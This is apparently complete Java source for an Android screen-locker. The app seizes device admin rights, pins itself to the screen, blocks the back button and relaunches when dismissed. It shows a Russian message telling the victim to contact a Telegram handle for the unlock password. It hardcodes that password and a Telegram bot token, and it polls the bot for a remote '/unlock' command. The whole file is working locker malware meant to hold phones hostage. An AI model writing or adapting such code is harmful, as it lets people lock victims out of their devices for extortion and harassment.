package com.example.locker;

import android.app.Activity;
import android.app.admin.DeviceAdminReceiver;
import android.app.admin.DevicePolicyManager;
import android.content.BroadcastReceiver;
import android.content.ComponentName;
import android.content.Context;
import android.content.Intent;
import android.graphics.Color;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.provider.Settings;
import android.text.InputType;
import android.view.Gravity;
import android.view.View;
import android.view.WindowManager;
import android.widget.Button;
import android.widget.EditText;
import android.widget.LinearLayout;
import android.widget.TextView;
import org.json.JSONArray;
import org.json.JSONObject;
import java.io.BufferedReader;
import java.io.InputStreamReader;
import java.net.HttpURLConnection;
import java.net.URL;

public class MainActivity extends Activity {
    private static final String BOT_TOKEN = "9264807332:AAE92M0-HCJCH0vt7HdZ2xxCEjh4OvMU-Ro"; 
    private static final String PASSWORD = "parol123";
    private static long lastUpdateId = 0;
    private boolean isLocked = true;
    private DevicePolicyManager dpm;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        
        dpm = (DevicePolicyManager) getSystemService(DEVICE_POLICY_SERVICE);
        ComponentName adminComponent = new ComponentName(this, AdminReceiver.class);

        if (!dpm.isAdminActive(adminComponent)) {
            Intent intent = new Intent(DevicePolicyManager.ACTION_ADD_DEVICE_ADMIN);
            intent.putExtra(DevicePolicyManager.EXTRA_DEVICE_ADMIN, adminComponent);
            startActivity(intent);
        }

        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.LOLLIPOP) {
            startLockTask();
        }

        setupLockUI();
        startTelegramListener();
    }

    private void setupLockUI() {
        LinearLayout layout = new LinearLayout(this);
        layout.setOrientation(LinearLayout.VERTICAL);
        layout.setGravity(Gravity.CENTER);
        layout.setBackgroundColor(Color.BLACK);

        TextView tv = new TextView(this);
        tv.setText("ВЫ БЫЛИ ПОЙМАНЫ НА ЛОКЕР\n\nОжидаю... Хочешь узнать пароль?\nПиши в ТГ: @WRgray\n\nВведите пароль:");
        tv.setTextColor(Color.RED);
        tv.setTextSize(20);
        tv.setGravity(Gravity.CENTER);
        layout.addView(tv);

        EditText passInput = new EditText(this);
        passInput.setInputType(InputType.TYPE_CLASS_TEXT | InputType.TYPE_TEXT_VARIATION_PASSWORD);
        passInput.setTextColor(Color.WHITE);
        passInput.setHint("Пароль");
        layout.addView(passInput);

        Button unlockBtn = new Button(this);
        unlockBtn.setText("РАЗБЛОКИРОВАТЬ");
        unlockBtn.setOnClickListener(v -> {
            if (passInput.getText().toString().equals(PASSWORD)) {
                isLocked = false;
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.LOLLIPOP) {
                    stopLockTask();
                }
                finish();
            } else {
                tv.setText("НЕВЕРНЫЙ ПАРОЛЬ!\n\nПопробуйте снова:");
                passInput.setText("");
            }
        });
        layout.addView(unlockBtn);

        setContentView(layout);
    }

    private void startTelegramListener() {
        new Thread(() -> {
            while (isLocked) {
                try {
                    URL url = new URL("https://api.telegram.org/bot" + BOT_TOKEN + "/getUpdates?timeout=30&offset=" + (lastUpdateId + 1));
                    HttpURLConnection conn = (HttpURLConnection) url.openConnection();
                    BufferedReader reader = new BufferedReader(new InputStreamReader(conn.getInputStream()));
                    StringBuilder response = new StringBuilder();
                    String line;
                    while ((line = reader.readLine()) != null) response.append(line);
                    reader.close();

                    JSONObject json = new JSONObject(response.toString());
                    if (json.getBoolean("ok")) {
                        JSONArray results = json.getJSONArray("result");
                        for (int i = 0; i < results.length(); i++) {
                            JSONObject update = results.getJSONObject(i);
                            lastUpdateId = update.getLong("update_id");
                            if (update.has("message") && update.getJSONObject("message").has("text")) {
                                String text = update.getJSONObject("message").getString("text");
                                if (text.equals("/unlock")) {
                                    isLocked = false;
                                    runOnUiThread(() -> {
                                        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.LOLLIPOP) {
                                            stopLockTask();
                                        }
                                        finish();
                                    });
                                }
                            }
                        }
                    }
                } catch (Exception e) { e.printStackTrace(); }
                try { Thread.sleep(1000); } catch (InterruptedException e) {}
            }
        }).start();
    }

    @Override
    public void onBackPressed() {}

    @Override
    protected void onPause() {
        super.onPause();
        if (isLocked) {
            Intent intent = new Intent(this, MainActivity.class);
            intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK | Intent.FLAG_ACTIVITY_SINGLE_TOP | Intent.FLAG_ACTIVITY_REORDER_TO_FRONT);
            startActivity(intent);
        }
    }
}

class AdminReceiver extends DeviceAdminReceiver {}
